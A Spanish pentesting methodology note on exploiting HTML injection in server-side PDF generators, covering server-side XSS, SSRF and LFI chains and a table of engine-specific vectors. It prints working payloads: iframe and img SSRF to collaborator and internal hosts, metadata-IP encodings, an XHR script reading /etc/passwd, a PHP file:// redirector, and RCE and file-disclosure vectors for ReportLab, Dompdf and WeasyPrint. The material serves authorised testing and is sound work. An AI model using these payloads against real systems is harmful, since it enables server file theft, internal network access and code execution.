---
tags:
  - Web/Red-Team
  - PDF-Injection
  - Pentesting/Explotacion
Descripción: "La cadena genérica —JavaScript server-side, SSRF, LFI— y el catálogo de vectores propios de cada motor, que es donde están los bugs de 2026"
Fecha de actualización: 2026-12-27
Nota previa: "[[01 - Detección y fingerprinting de generadores de PDF]]"
Nota siguiente: "[[03 - Inyección en el formato PDF]]"
Area: "[[PDF Injection.base|PDF Injection]]"
---

La HTML injection en un generador de PDF escala por dos caminos: la **cadena genérica** cuando el motor es un navegador, y los **vectores propios** de cada librería cuando no lo es. El [[01 - Detección y fingerprinting de generadores de PDF|fingerprint]] decide cuál de los dos aplicas.

# Vía A · El motor es un navegador

## Ejecución de JavaScript (Server-Side XSS)

Confirmado que el HTML se interpreta, se prueba la ejecución de JS:

```html
<script>document.write('test1')</script>
```

Si `test1` aparece en el PDF, <mark style="background: #FFB86CA6;">el backend ejecutó nuestro JavaScript</mark>. El primer abuso es filtrar la ruta de trabajo:

```html
<script>document.write(window.location)</script>
```

```text
file:///var/www/html/secretfolder/tmp_wkhtmlto_pdf_3CxtnJ.html
```

> [!success]+ Qué te acaba de decir esa línea
> Tres cosas: que el JS se ejecuta **en el servidor**, la ruta de trabajo del generador, y —por el nombre del fichero temporal— el motor exacto. Es el punto de partida para el LFI.

## SSRF

El motor descarga los recursos del HTML, así que cualquier etiqueta con URL genera una petición desde el servidor. `<img>` y `<link>` dan **SSRF ciega**; `<iframe>` da **SSRF completa** (la respuesta se renderiza en el PDF):

```html
<img src="http://COLLABORATOR/ssrftest1">
<link rel="stylesheet" href="http://COLLABORATOR/ssrftest2">
<iframe src="http://COLLABORATOR/ssrftest3"></iframe>
<iframe src="http://127.0.0.1:8080/api/users" width="800" height="500"></iframe>
```

<mark style="background: #FFB86CA6;">El PDF contiene la respuesta de la API interna</mark>, convirtiendo una factura en un lector de la red interna. Para metadatos cloud, `gopher://` y el resto del repertorio: [[03 - Explotación de SSRF]].

Etiquetas alternativas cuando `<iframe>` o `<img>` están filtradas — todas provocan una petición saliente, y rara vez están todas en la misma blacklist:

```html
<input type="image" src="http://COLLABORATOR/">
<video src="http://COLLABORATOR/"></video>
<svg><image href="http://COLLABORATOR/"></image></svg>
<embed src="http://COLLABORATOR/">
<object data="http://COLLABORATOR/"></object>
<base href="http://COLLABORATOR/">
```

Y para saltar filtros de IP interna, codificaciones alternativas de `169.254.169.254` que muchos validadores no normalizan: <mark style="background: #FFB8EBA6;">`[2002:a9fe:a9fe::]` (6to4) y `[64:ff9b::a9fe:a9fe]` (NAT64)</mark>.

## LFI

Con JS, vía `XMLHttpRequest` y `file://`, codificando en base64 para que el PDF no corrompa el contenido:

```html
<script>
function addNewlines(s){var r='';while(s.length>0){r+=s.substring(0,100)+'\n';s=s.substring(100)}return r}
x = new XMLHttpRequest();
x.onload = function(){ document.write(addNewlines(btoa(this.responseText))) };
x.open("GET", "file:///etc/passwd");
x.send();
</script>
```

Sin JS, con etiquetas que embeben ficheros:

```html
<iframe src="file:///etc/passwd" width="800" height="500"></iframe>
<object data="file:///etc/passwd" width="800" height="500"></object>
```

Si el `iframe` con `file://` sale vacío, <mark style="background: #FF5582A6;">el truco que lo desbloquea es SSRF + redirección</mark>: un redirector propio que responda `Location: file://`.

```php
<?php header("Location: file://" . $_GET['url']); ?>
```

```html
<iframe src="http://172.17.0.1:8000/redirector.php?url=%2fetc%2fpasswd" width="800" height="500"></iframe>
```

> [!important]+ Por qué el redirector funciona
> El motor valida el esquema de la URL **que tú escribes**, no el de la URL a la que acaba llegando. <mark style="background: #8000E1A6;">La validación ocurre una vez, antes de la primera petición; la redirección se sigue después, sin volver a validar</mark>. Es exactamente el mismo fallo que el `CVE-2025-68616` de WeasyPrint, donde `urllib` seguía las redirecciones sin revalidar y saltaba la protección anti-SSRF. Es el bypass más reutilizable de todo el sub-tema: si un motor filtra `file://`, prueba el redirector antes de darlo por cerrado.

# Vía B · Vectores propios de cada motor

Cuando el motor no es un navegador, `<script>` no hace nada y hay que atacar **su** superficie. Esto es lo que el material clásico no cubre y donde están los hallazgos de 2026:

| Motor | Vector | `Payload` / mecanismo | Impacto |
| - | - | - | - |
| **ReportLab** | <mark style="background: #FF5582A6;">Deserialización `pickle`</mark> en `decode_label`, disparada por el atributo `label` | `<onDraw name="..." label="<pickle>"/>` | **RCE** · corregido en 4.4.8 |
| **Dompdf** | `@font-face` con `src:url` a un `.php` que queda en la caché de fuentes | `@font-face{src:url(http://a/x.php)}` | **RCE** · `CVE-2022-28368`, v1.2.1 |
| **Dompdf** | Oráculo de existencia de ficheros por tiempo/memoria con 5 250 `@font-face` | mismo, en bucle | Oráculo · `CVE-2026-55555`, v3.1.6 (NVD 2,3 · GitHub 7,5) |
| **WeasyPrint** | <mark style="background: #FF5582A6;">Los bytes de cualquier imagen van a `Image.open` de Pillow sin allowlist de formato</mark>: si hay Ghostscript en el host, Pillow elige `EpsImagePlugin` y le pasa el EPS/PS del atacante | `<img src="data:image/x,%!PS…">`, valor CSS `image`, referencia SVG | **RCE** si el Ghostscript tiene un bypass de `-dSAFER` · `CVE-2026-106443`, CVSS 8,8, v70.0 |
| **WeasyPrint** | `<link rel="attachment">` adjunta ficheros arbitrarios al PDF | `href="file:///etc/passwd"` + `pdfdetach -saveall` | **LFI** · `CVE-2024-28184`, v61.2 |
| **WeasyPrint** | `urllib` sigue redirecciones sin revalidar | redirector a `file://` o a IP interna | **SSRF/LFI** · `CVE-2025-68616`, v68.0 |
| **WeasyPrint** | `xmp_metadata` y `stylesheets` ignoran el `url_fetcher` del documento | — | SSRF · `CVE-2026-55073`, v70.0 |
| **WeasyPrint** | Atributo `background` sin escapar, inyectado en `background-image:url()` | `background="x);…"` | Inyección CSS · `CVE-2026-49452`, v69.0 |
| **Browsershot** | Rutas UNC: su blocklist `$unsafeProtocols` no las contempla | `\\localhost\etc\passwd` | **LFI** |
| **mPDF** | *Billion laughs* en el parser SVG (`src/Image/Svg.php`) | <mark style="background: #FFB86CA6;">482 bytes → ~1 GB de RAM</mark> | DoS |
| **mPDF** | `is_dir()` emite un *warning* que se filtra al PDF | ruta a un directorio | Enumeración de FS |
| **TCPDF** | `getimagesize()` falla y vuelca la ruta absoluta | imagen inexistente | Fuga de rutas · bypass con `&#102;ile:` y `..%2f` |
| **ReLaXed** | El guion de Pug rompe la plantilla y ejecuta JS | `-` al inicio de línea | **RCE** |

> [!danger]+ Los dos vectores de RCE merecen trato aparte
> `ReportLab` y `Dompdf` llevan a **ejecución de código en el servidor**. Confirma con el mínimo imprescindible —un `id`, una petición saliente a tu Collaborator desde el proceso— y **para ahí**. Subir una web shell en un engagement de bug bounty, aunque el alcance cubra RCE, suele estar explícitamente prohibido. <mark style="background: #FF5582A6;">Y `ReportLab` tiene ~50 millones de descargas al mes</mark>: el impacto por *blast radius* se argumenta solo.

> [!danger]+ El vector de WeasyPrint que atraviesa el aislamiento de red
> `CVE-2026-106443` (GHSA-r543-q48m-4c9j, 2026-10-07, CVSS **8,8**, corregido en **70.0**) merece su propio aviso porque <mark style="background: #FF5582A6;">rompe la defensa que recomienda todo el mundo</mark>. El fallo: WeasyPrint lee los bytes de una imagen y se los pasa a `Image.open` de Pillow *sin comprobar el formato*; Pillow elige el handler por la firma de bytes, y para EPS/PS elige `EpsImagePlugin`, que **invoca el binario de Ghostscript** para rasterizar. El propio aviso lo resume: *"it dispatches untrusted bytes to a format handler capable of invoking an external interpreter"*.
>
> Dos consecuencias operativas:
>
> 1. **Uno de los puntos de entrada es un `data:` URI**, junto al `<img src>`, el valor CSS `image` y la referencia desde SVG. <mark style="background: #8000E1A6;">Un `data:` no sale a la red</mark>: `network_mode: none` y el `url_fetcher` restringido —las dos mitigaciones estrella de [[05 - Prevención de la generación de PDF|la nota 05]]— **no lo paran**.
> 2. **Depende del entorno, no del payload.** Si el contenedor no tiene Ghostscript instalado, la ruta EPS no se alcanza. El aviso lo dice expresamente, y por eso conviene comprobarlo antes: un PDF de salida con `Producer: GPL Ghostscript` delata que el binario está ahí.
>
> Es el hallazgo de un pentest financiado por NLnet (Stefan Vink, Radically Open Security) y fue el único *High* de aquella auditoría.

> [!warning]+ El otro vector de `WeasyPrint` que casi nadie prueba
> `<link rel="attachment" href="file:///etc/passwd">` **no muestra nada en el PDF**. El fichero va **adjunto**, no renderizado, así que el atacante que solo mira la página concluye que no funcionó. Hay que extraerlo:
> ```shell-session
> $ pdfdetach -list  out.pdf
> $ pdfdetach -saveall out.pdf
> ```
> <mark style="background: #8000E1A6;">Es el recordatorio general del sub-tema: el PDF tiene más superficie que la página</mark> — adjuntos, metadatos, anotaciones, capas. Mirar solo lo renderizado deja la mitad fuera.

# La cadena de escalada, de un vistazo

```mermaid
flowchart LR
    A["HTML injection<br>en el generador"] --> B{"¿el motor<br>es navegador?"}
    B -->|"sí"| C["Server-Side XSS<br>document.write"]
    B -->|"no"| D["Vectores propios<br>del motor"]
    C --> E["window.location<br>→ ruta local"]
    C --> F["SSRF<br>iframe a servicios internos"]
    C --> G["LFI<br>XHR a file:// + base64"]
    D --> F
    D --> H["LFI<br>attachment / UNC / redirector"]
    D --> K["RCE<br>pickle · @font-face · Pug"]
    F --> I["datos de la red interna"]
    G --> J["ficheros del servidor"]
    H --> J
```

> [!important]+ El orden que rinde
> SSRF ciega primero (es lo que confirma el bug y ya es reportable), después `window.location` si hay JS, después LFI, y el vector específico del motor al final —porque requiere saber la versión exacta y es el más ruidoso—. <mark style="background: #8000E1A6;">Saltar al CVE de RCE antes de haber confirmado una simple petición saliente es invertir el orden del riesgo</mark>.

> [!info]+ Fuentes
> Vectores por motor y PoCs: [Hakai Security — *"PDF generators: 0-days on your invoices"* (jun-2026)](https://yokai.hakaisecurity.io/) · CVEs verificados individualmente contra [NVD](https://nvd.nist.gov/) el 2026-12-27 · el de Ghostscript, contra su advisory: [GHSA-r543-q48m-4c9j](https://github.com/Kozea/WeasyPrint/security/advisories/GHSA-r543-q48m-4c9j) · payloads SSRF/LFI genéricos: [HackTricks — Server Side XSS (Dynamic PDF)](https://book.hacktricks.wiki/en/pentesting-web/xss-cross-site-scripting/server-side-xss-dynamic-pdf.html).
